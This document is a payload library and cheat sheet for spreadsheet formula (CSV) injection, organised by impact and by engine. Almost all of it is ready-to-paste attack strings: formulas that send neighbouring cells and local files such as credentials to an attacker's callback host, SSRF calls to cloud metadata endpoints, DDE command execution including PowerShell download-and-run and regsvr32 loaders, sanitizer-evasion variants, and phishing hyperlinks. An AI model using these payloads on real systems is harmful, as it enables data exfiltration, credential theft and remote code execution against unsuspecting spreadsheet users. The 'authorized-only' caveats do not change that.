# Payload Library & Cheat Sheet

Copy-paste payloads grouped by impact, then by engine. Replace `‹…›`. Keep everything
scoped: your own canary cells, your own callback host, `calc.exe` as the only DDE PoC.
⚑ DDE/command-exec, local-file-read, and server-side-RCE lines are **lab/authorized-only**.

Legend: `‹…›` placeholder · `★` high-signal. Engines: XL / LO / GS / NM / SS (`03`).

---

## 0. Detection (fire these first)

```
=1+1                               # ★ renders 2 ⇒ live; "=1+1" ⇒ text/neutralized  [all]
=1+1+csvinj_‹field›                # per-field marker
=SUM(1,1)   =NOW()   =TODAY()      # function-identity proof
=1+2";=1+2                         # escape/reflection probe (read raw CSV bytes)
# then: Save As CSV → reopen → recheck  (save-and-reopen regression, ★)
```

Blind / second-order (you never see the export) — out-of-band to your host:
```
=IMPORTXML("http://‹CANARY›.oast.site/?f=‹field›","//a")     # GS
=WEBSERVICE("http://‹CANARY›.oast.site/?f=‹field›")          # LO / legacy XL
=HYPERLINK("http://‹CANARY›.oast.site/?f=‹field›","view")    # all (needs a click)
```

---

## 1. Data exfiltration (adjacent cells = other users' data)

```
# HYPERLINK — on click, every engine  ★
=HYPERLINK("http://‹YOUR-HOST›/l?x="&A1&"|"&B1,"Open report")
=HYPERLINK("http://‹YOUR-HOST›/l?x="&TEXTJOIN("|",TRUE,A1:F1),"open")

# WEBSERVICE — on open, LO / legacy XL  ★
=WEBSERVICE("http://‹YOUR-HOST›/?x="&A1)
=IFERROR(WEBSERVICE("http://‹YOUR-HOST›/?x="&TEXTJOIN("|",TRUE,A1:F1)),"")

# Google Sheets — IMPORT* / IMAGE  ★
=IMPORTXML(CONCAT("http://‹YOUR-HOST›/?v=",CONCATENATE(A2:E2)),"//a")
=IFERROR(IMPORTDATA(CONCAT("http://‹YOUR-HOST›/save/",JOIN(",",B3:B18))),"")
=IMPORTHTML(CONCAT("http://‹YOUR-HOST›/?v=",A1),"table",1)
=IMPORTFEED(CONCAT("http://‹YOUR-HOST›/rss?v=",A1))
=IMAGE("http://‹YOUR-HOST›/p.png?x="&A1)                      # silent, no click  ★
=IMAGE("http://‹YOUR-HOST›/p?x="&TEXTJOIN(",",1,A:A))         # live re-exfil on recalc  ★
```

---

## 2. SSRF

```
# Google Sheets (external by default; internal if evaluated server-side)
=IMPORTXML("http://‹INTERNAL-OR-CANARY›/","//a")
=IMPORTDATA("http://‹INTERNAL›/")
=IMAGE("http://‹INTERNAL›/ping.png")
=IMPORTHTML("http://‹INTERNAL›/","table",1)
=IMPORTFEED("http://‹INTERNAL›/feed")

# LibreOffice / legacy Excel
=WEBSERVICE("http://‹INTERNAL›:‹port›/")

# Cloud metadata (authorized-only; server-side eval)
=IMPORTDATA("http://169.254.169.254/latest/meta-data/iam/security-credentials/")
=IMPORTXML("http://metadata.google.internal/computeMetadata/v1/","//a")
```

---

## 3. Local file read  (lab/authorized-only)

```
# LibreOffice
=WEBSERVICE("file:///etc/passwd")
=WEBSERVICE("file:///C:/Windows/win.ini")
=WEBSERVICE(CONCATENATE("http://‹YOUR-HOST›/f?d=",ENCODEURL(WEBSERVICE("file:///etc/passwd"))))
=WEBSERVICE(CONCAT("http://‹YOUR-HOST›/?d=",ENCODEURL(WEBSERVICE("file:///var/www/.env"))))

# Excel legacy external reference
='file:///C:/path/[secret.xlsx]Sheet1'!A1

# DDE file-dump (Windows)
=cmd|'/c type %USERPROFILE%\.aws\credentials > \\‹YOUR-HOST›\s\o'!A1
```

---

## 4. DDE / command execution  (lab/authorized-only)

```
# Canonical
=cmd|'/c calc'!A1
=cmd|'/C calc.exe'!A0
=cmd|'/C calc'!'A1'

# Data-looking prefixes (bypass "=" blocklist / "looks numeric" checks)
+cmd|'/c calc'!A1
-1+cmd|'/c calc'!A1
@SUM(1+1)*cmd|'/C calc'!A0
=2+5+cmd|' /C calc'!A0
=AAAA+BBBB-CCCC&"Hello"/12345&cmd|'/c calc.exe'!A

# PowerShell download-exec (real RCE)
=cmd|'/C powershell IEX(wget http://‹YOUR-HOST›/shell.exe)'!A0
=cmd|'/c powershell -w hidden $e=(New-Object System.Net.WebClient).DownloadString('http://‹YOUR-HOST›/a');IEX $e'!A1

# LOLBins / alternate services
=rundll32|'URL.dll,OpenURL calc.exe'!A
=MSEXCEL|'\..\..\..\Windows\System32\regsvr32 /s /n /u /i:http://‹host›/x.sct scrobj.dll'!A1

# DDE() function form (XL / LO)
=DDE("cmd";"/C calc";"__DdeLink_60_870516294")
DDE("cmd";"/C calc";"!A0")A0

# Dictionary-filter evasion (ignored spaces / CHAR build)
=         cmd|'/c calc.exe'!A
=    C    m D                    |        '/        c       c  al  c      .  e  x  e  '   !   A
=cmd|'/c '&CHAR(99)&CHAR(97)&CHAR(108)&CHAR(99)&'.exe'!A1
```

---

## 5. Hyperlink phishing

```
=HYPERLINK("http://‹YOUR-HOST›/login","⚠ Action required: re-verify your account")
=HYPERLINK("http://‹YOUR-HOST›/Invoice_Q4.xlsm","Download updated invoice")
=HYPERLINK("http://‹YOUR-HOST›/verify?email="&A1,"Confirm your details")
```

---

## 6. Sanitizer bypass (prepend/wrap tricks)

```
+cmd|'/c calc'!A1                 # only '=' blocked
-1+WEBSERVICE("http://‹host›/?x="&A1)
@SUM(1+1)*cmd|'/C calc'!A0
‹0x09›=cmd|'/c calc'!A1           # leading TAB byte
"‹0x0D›=HYPERLINK("http://‹host›","x")"   # leading CR in a quoted field
＝cmd|'/c calc'!A1                # full-width '=' (U+FF1D)
‹benign›,=cmd|'/c calc'!A1        # separator breakout → new cell
%3Dcmd|'/c calc'!A1               # decode-after-sanitize (%3D → '=')
# then ALWAYS: Save As CSV → reopen → recheck (Excel strips '/quotes → formula reactivates)
```

---

## 7. Server-side spreadsheet injection  (lab/authorized-only)

```
=1+1   =NOW()                     # detect server-side evaluation (computed value in output)
=WEBSERVICE("http://169.254.169.254/latest/meta-data/iam/security-credentials/‹role›")
=WEBSERVICE(CONCAT("http://‹YOUR-HOST›/?d=",ENCODEURL(WEBSERVICE("file:///proc/self/environ"))))
=INFO("directory")   =CELL("filename")    # locate writable staging dir
=cmd|'/c echo ‹b64-chunk›>> %TEMP%\p.b64'!A1
=cmd|'/c certutil -decode %TEMP%\p.b64 %TEMP%\p.ps1 & powershell -e ...'!A1
```

---

## One-line spray (unknown viewer, blind export)

```
=HYPERLINK("http://‹YOUR-HOST›/?f=‹field›","view")   # impactful in XL/LO/GS/NM (needs click)
```
Plus one silent probe per engine family:
```
=IMPORTXML("http://‹YOUR-HOST›/?gs&f=‹field›","//a")   # GS
=WEBSERVICE("http://‹YOUR-HOST›/?lo&f=‹field›")        # LO / legacy XL
```
